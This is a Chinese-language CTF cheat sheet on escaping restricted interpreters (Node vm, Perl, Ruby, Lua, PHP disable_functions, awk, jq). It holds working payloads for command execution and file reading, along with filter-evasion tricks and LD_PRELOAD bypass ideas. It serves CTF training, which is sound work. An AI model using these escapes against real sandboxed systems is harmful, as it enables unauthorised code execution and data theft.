---
title: CTF Misc - 多语言沙箱逃逸
categories: ["misc"]
topics:
  - sandbox escape
  - Node.js jail
  - Perl jail
  - Ruby jail
  - Lua jail
  - PHP disable_functions
  - awk
  - jq
signals:
  - jail
  - sandbox
  - nodejs
  - perl
  - ruby
  - lua
  - disable_functions
  - awk
  - jq
load_when: 题目只允许在受限解释器/表达式里执行代码（Node vm、Perl/Ruby/Lua/awk/jq 过滤、PHP disable_functions），需要绕过限制读文件/执行命令。
---

# CTF Misc - 多语言沙箱逃逸

> **适用版本**: Node 20，Perl 5.38，Ruby 3.3，Lua 5.4，PHP 8.3，gawk 5.3，jq 1.7
> **最后更新**: 2026-11-28
> **覆盖**: Node vm/原型链、Perl open/魔法、Ruby 反引号、Lua 沙箱、PHP disable_functions、awk system、jq 文件读取
> **参考**: PayloadsAllTheThings, Node vm 文档, perldoc perlsec, Lua manual, jq manual

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [沙箱逃逸通用思路](#沙箱逃逸通用思路)
  - [Node.js 沙箱](#nodejs-沙箱)
  - [Perl 受限环境](#perl-受限环境)
  - [Ruby 与符号](#ruby-与符号)
  - [Lua 沙箱](#lua-沙箱)
  - [PHP disable_functions](#php-disable_functions)
  - [awk 与 jq](#awk-与-jq)
  - [绕过过滤的通法](#绕过过滤的通法)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

这类题给一个“只能输入表达式/短代码”的入口（`eval`、`vm.runInNewContext`、`jq` 过滤器、`awk` 程序），目标是读出 flag。先找“**能触达外部对象的路径**”。

五分钟内做完：

1. 确认解释器/版本/禁用函数。
2. 找可用的危险原语：`require`、`process`、`File`、`io`、反引号、`system`。
3. 找 filter 的黑名单与正则。
4. 找字符串拼接/编码绕过。
5. 先尝试读文件（比命令执行容易）。

| 现象 | 推断 | 下一步 |
|---|---|---|
| `vm.runInNewContext` | Node 沙箱 | 原型链/构造函数逃逸 |
| 禁用 `system`/`exec` | PHP | 列目录找替代函数 |
| 只让写 `jq` 表达式 | jq | `input_filename`/`env` |
| awk 一行 | awk | `system()`/`getline` |
| 过滤关键字 | WAF | 编码/拼接/无字母 |

## 核心知识点

### 沙箱逃逸通用思路

1. **从对象图找 host 对象**：`this.constructor.constructor('return process')()`。
2. **原型链/修改内建**：污染 `Object.prototype` 让宿主代码执行。
3. **错误对象栈**：`Error.prepareStackTrace` 拿 `caller`。
4. **反射/代理**：`Proxy` 拦截 get 触发。
5. **模块加载**：`require`/`import` 动态。
6. **编码绕过**：`String.fromCharCode`、模板、unicode。

### Node.js 沙箱

`vm` 不是安全边界。常见逃逸：

```js
this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id')
```

变体：

- `process` 拿不到时用 `global.process`；
- `require` 被删 → `module.constructor._load`；
- `Buffer`/`process.binding`；
- `arguments.callee.caller`；
- `Error.prepareStackTrace` + `getThis`。

`isolated-vm` 才是真隔离；`vm2` 有 CVE（原型污染逃逸）。

### Perl 受限环境

常用原语：

```perl
`id`                 # 反引号
system("id");
open(my $fh, "<", "/flag");
print <$fh>;
```

过滤严格时：

- `open` 两参数模式注入（`open(FH, $x)`，`$x` 以 `|` 开头执行）；
- `readpipe`；
- `eval` 字符串；
- `%ENV`；
- `glob`。

### Ruby 与符号

```ruby
`id`
system("id")
IO.read("/flag")
File.open("/flag").read
```

`eval`/`instance_eval`；`send`/`public_send` 调私有方法；`Kernel#open` 管道注入。

### Lua 沙箱

`os.execute`、`io.open`、`loadstring`：

```lua
os.execute("id")
print(io.open("/flag"):read("*a"))
loadstring("os.execute('id')")()
```

沙箱常删 `os`/`io`，但可通过 `debug` 库、`package.loadlib`、`getfenv` 拿回。

### PHP disable_functions

`disable_functions` 只禁函数名，不禁扩展/绕过：

- **LD_PRELOAD**：`putenv` + `mail()`/`error_log` 触发；
- **`pcntl_exec`**（若未禁）；
- **`ImageMagick`/`ffi`**；
- **`imap_open`**（老）；
- **`chdir`+`ini_set`** 改 `open_basedir`；
- **`glob`/`scandir`/`file_get_contents`** 读文件；
- **`proc_open` 替代**：`popen`、`shell_exec` 常一起禁。

```php
print_r(scandir('/'));
echo file_get_contents('/flag');
```

### awk 与 jq

awk：

```awk
BEGIN { system("id") }
BEGIN { while ((getline line < "/flag") > 0) print line }
```

jq：

```jq
$ENV
input_filename
"\(now)"
```

jq 能读 `env`/文件（`--rawfile`），不能直接执行命令，但可配合 `-f`/`input` 泄露。

### 绕过过滤的通法

- 大小写/编码：`\x73ystem`、`${IFS}`；
- 拼接：`"sys"+"tem"`；
- 动态属性：`obj["sys"+"tem"]`；
- 注释/换行；
- Unicode 同形；
- 无字母 payload（bash `$'\x..'`）。

## 攻击链与解题流程

### Step 1：枚举解释器

版本、可用库、禁用列表、过滤正则。

### Step 2：找文件读取

比命令执行更易；`file_get_contents`/`File.read`/`io.open`。

### Step 3：找命令执行

反引号/system/require child_process；确认回显/外带。

### Step 4：绕过

编码/拼接/替代函数/原型链。

### Step 5：外带

DNS/HTTP；或直接打印。

### Step 6：验证

读 `/etc/passwd` 与 flag；确认无副作用。

## 常见变体与绕过

- **无字母数字**：`$'\x63\x61\x74'`。
- **长度限制**：分步写文件再执行。
- **只回显布尔**：盲注/时间。
- **Node vm2**：原型污染 CVE。
- **Perl taint**：`-T` 下仍可 `open`。
- **Lua sandbox**：`debug.getregistry`。

## 工具与脚本模板

```js
// Node vm 逃逸
this.constructor.constructor('return process')().mainModule.require('child_process').execSync('cat /flag').toString()
```

```perl
# Perl 读文件
open(F, "<", "/flag"); print <F>;
# 管道注入
open(F, "|id"); close F;
```

```ruby
# Ruby
puts `cat /flag`
puts File.read("/flag")
```

```lua
-- Lua
print(io.open("/flag"):read("*a"))
os.execute("cat /flag")
```

```php
<?php
echo file_get_contents('/flag');
print_r(scandir('/'));
?>
```

```awk
BEGIN { system("cat /flag") }
```

## 易错点与验证

| 现象 | 原因 | 处理 |
|---|---|---|
| `require` 未定义 | 沙箱删了 | 用 `module.constructor._load` |
| `process` 拿不到 | 上下文隔离 | 原型链/构造器 |
| PHP 函数禁用 | disable_functions | 换函数/LD_PRELOAD |
| Lua 无 io | 沙箱 | `debug`/`package` |
| 过滤大小写 | 正则 | 编码/拼接 |
| 无回显 | 盲 | 外带/DNS |

验证：读 `/etc/passwd`；命令输出编码正确；flag 格式符合。

## 进阶方向

- V8 沙箱与 `isolated-vm` 边界。
- PHP FFI/扩展绕过。
- 无字母 RCE 生成器。
- 解释器侧信道（时间/错误）。
- 自定义 DSL 沙箱审计。

## 参考来源

- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) — 访问于 2026-11-28
- [Node vm 文档](https://nodejs.org/api/vm.html) — 访问于 2026-11-28
- [perlsec](https://perldoc.perl.org/perlsec) — 访问于 2026-11-28
- [Lua 5.4 手册](https://www.lua.org/manual/5.4/) — 访问于 2026-11-28
- [PHP disable_functions](https://www.php.net/manual/en/ini.core.php#ini.disable-functions) — 访问于 2026-11-28
- [jq 手册](https://jqlang.github.io/jq/manual/) — 访问于 2026-11-28
- [GNU awk 手册](https://www.gnu.org/software/gawk/manual/) — 访问于 2026-11-28
- [ctf-wiki Web](https://ctf-wiki.org/web/introduction/) — 访问于 2026-11-28
